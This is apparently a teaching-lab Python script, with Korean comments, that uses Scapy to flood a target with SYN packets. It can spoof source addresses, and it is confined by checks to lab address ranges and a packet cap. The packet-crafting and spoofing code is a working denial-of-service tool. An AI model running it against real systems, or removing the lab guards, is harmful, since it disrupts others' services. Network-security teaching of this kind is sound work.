#!/usr/bin/env python3
"""실습 2-3: Scapy로 SYN 패킷을 한꺼번에 보내 SYN 플러드를 흉내 낸다.

attacker 컨테이너 안에서만 실행한다.
    docker compose exec attacker python3 /lab/labs/ch02/syn_flood.py --count 1500
    docker compose exec attacker python3 /lab/labs/ch02/syn_flood.py --count 1500 --spoof

--spoof 를 주면 출발지 주소를 외부망 문서용 대역(203.0.113.0/24) 안에서 무작위로 고른다.
실습실 밖 주소는 쓰지 않는다. 목적지는 DMZ와 내부망 주소만 받는다.
"""
import argparse, ipaddress, random, time
from scapy.all import IP, TCP, conf, send

ALLOWED_DST = [ipaddress.ip_network(n) for n in ("198.51.100.0/24", "10.20.30.0/24")]
SPOOF_NET = ipaddress.ip_network("203.0.113.0/24")
TAKEN = {"203.0.113.10", "203.0.113.20", "203.0.113.254"}   # 실제로 있는 노드는 빼 준다

p = argparse.ArgumentParser()
p.add_argument("--target", default="198.51.100.10")
p.add_argument("--port", type=int, default=80)
p.add_argument("--count", type=int, default=1500)
p.add_argument("--spoof", action="store_true")
a = p.parse_args()

dst = ipaddress.ip_address(a.target)
if not any(dst in n for n in ALLOWED_DST):
    raise SystemExit(f"{a.target} 는 실습실 DMZ·내부망 주소가 아닙니다. 중단합니다.")
if not 1 <= a.count <= 5000:
    raise SystemExit("--count 는 1~5000 사이로 준다.")

pool = [str(h) for h in SPOOF_NET.hosts() if str(h) not in TAKEN]
pkts = []
for _ in range(a.count):
    src = random.choice(pool) if a.spoof else None
    ip = IP(dst=a.target, src=src) if src else IP(dst=a.target)
    pkts.append(ip / TCP(sport=random.randint(1024, 65535), dport=a.port,
                         flags="S", seq=random.getrandbits(32)))

kind = "위조 출발지" if a.spoof else "내 주소"
print(f"[attacker] {a.target}:{a.port} 로 SYN {a.count}개 전송 시작 (출발지: {kind})")
t0 = time.time()
send(pkts, verbose=False)
dt = time.time() - t0
srcs = len({p[IP].src for p in pkts})
print(f"[attacker] {a.count}개를 {dt:.1f}초에 보냄 (초당 약 {a.count/dt:.0f}개, 출발지 {srcs}곳)")
